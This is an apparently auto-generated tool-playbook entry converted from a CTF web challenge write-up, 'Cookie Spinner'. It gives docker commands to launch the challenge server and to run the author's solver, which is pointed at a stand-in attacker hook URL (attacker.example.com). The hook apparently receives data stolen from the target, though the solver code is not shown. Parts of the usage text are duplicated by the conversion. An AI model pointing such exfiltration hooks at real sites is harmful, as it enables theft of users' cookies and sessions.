---
id: challenge-cookie-spinner-53e5d9
name: Cookie Spinner
description: Do you like cookies? If so, go here now!
category: web
triggers: [cookie spinner, general, my ctf challenges, cookie, spinner]
tools: [docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-8bef47cc6190
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Cookie Spinner

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-my-ctf-challenges-8bef47cc6190.json` (`TECH-CB8D9CDADDA0B04D`)
**Source validation:** `imported`

## When to use

- Cookie Spinner
- general
- My CTF Challenges

## Steps

### 1. Usage

Launch a challenge server: Run the author's solver: where http://attacker.example.com is an origin forwarded to http://localhost:8080.

```bash
docker compose up
```

### 2. Usage (command 2)

Launch a challenge server: Run the author's solver: where http://attacker.example.com is an origin forwarded to http://localhost:8080.

```bash
docker run -it \
    -e SECCON_URL=http://localhost:3000 \
    -e HOOK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solver)
```

## Placeholders to review

`SECCON_URL`, `HOOK_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
